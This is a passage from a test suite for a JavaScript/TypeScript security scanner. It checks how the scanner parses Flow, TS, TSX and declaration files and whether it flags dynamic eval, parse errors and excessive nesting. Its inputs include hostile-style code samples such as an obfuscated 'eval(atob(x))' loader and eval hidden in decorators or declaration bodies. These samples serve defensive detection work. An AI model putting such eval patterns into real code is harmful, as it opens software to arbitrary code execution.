    expect(issues('type T = {| a: 1 |};\neval(x)', 'ts')).toEqual(['js.parse-error']);
    expect(issues('// @flow\nconst a: number = 1 +;')).toEqual(['js.parse-error']);
  });

  // Flow reads `eval < T > (x)` as a call; an engine reads it as two comparisons, which is what runs.
  it('does not read as Flow a file that JavaScript reads cleanly', () => {
    expect(issues("import a from 'b';\n// @flow\nconst r = eval < T > (x);")).toEqual([]);
  });

  // A script reads `<!--` as a comment; the first reading does not. When no reading is clean, the first stands.
  it('keeps the first reading when no other reads cleanly', () => {
    expect(issues('let q; let q;\nx = 1 <!-- eval(y)\n')).toEqual(['js.eval-dynamic', 'js.parse-error']);
    expect(issues('x = 1 <!-- eval(y)\n')).toEqual([]);
  });

  // T-G6: a declaration file may give a constant a value or a declared class a method body, as bundled .d.ts
  // files do; the parser still reads the value and the body, which are analyzed.
  it('accepts values and bodies in a declaration file only', () => {
    expect(issues('export const Ops = { PROMOTE: "promote" };\ndeclare class Card { ping(m: string) {} }', 'dts')).toEqual([]);
    expect(issues('export const Ops = { run: eval(x) };', 'dts')).toEqual(['js.eval-dynamic']);
    expect(issues('declare class Card { ping(m: string) { eval(m) } }', 'dts')).toEqual(['js.eval-built']);
    expect(issues('declare class Card { ping(m: string) {} }', 'ts')).toEqual(['js.parse-error']);
  });

  it('analyzes the code of a file read the second way', () => {
    expect(issues('export @dec class A { m() { eval(x); } }', 'ts')).toEqual(['js.eval-dynamic']);
  });

  it.each([
    ['ts', "@dec(eval(atob(x))) class A {}"],
    ['js', 'class A { @dec(eval(x)) m() {} }'],
    ['ts', 'class A { accessor x = eval(y); }'],
  ] as const)('analyzes the code in decorators and accessors (%s): %s', (flavor, src) => {
    expect(issues(src, flavor)).toContain('js.eval-dynamic');
  });

  it('reports trees deeper than the limit', () => {
    expect(issues(`x = ${'['.repeat(100)}1${']'.repeat(100)}`, 'js', 50)).toEqual(['js.too-deep']);
    expect(issues(`x = ${'['.repeat(20)}1${']'.repeat(20)}`, 'js', 50)).toEqual([]);
  });

  it('reports nesting that overflows the parser stack', () => {
    expect(issues(`${'('.repeat(30_000)}1${')'.repeat(30_000)}`)).toEqual(['js.too-deep']);
  });

  it('parses TypeScript and TSX by flavor', () => {
    expect(issues('const id = <T,>(a: T): T => a; eval(s as string)', 'ts')).toEqual(['js.eval-dynamic']);
    expect(issues('const el = <div title={x as string} />; eval(y)', 'tsx')).toEqual(['js.eval-dynamic']);
    expect(issues('const el = <div />; eval(y)', 'js')).toEqual(['js.eval-dynamic']);
  });

  it('reports nothing on ordinary code', () => {
    const src = [
      "import { execFile } from 'node:child_process';",
      "import { readFile } from 'node:fs/promises';",
      'export async function main(path) {',
      "  const cfg = JSON.parse(await readFile(path, 'utf8'));",
      "  const res = await fetch('https://example.invalid/api', { method: 'POST', body: JSON.stringify(cfg) });",
      "  execFile('git', ['status'], () => {});",
      '  return res.ok ? `done: ${cfg.name}` : null;',
      '}',
    ].join('\n');
    expect(issues(src)).toEqual([]);
  });
});
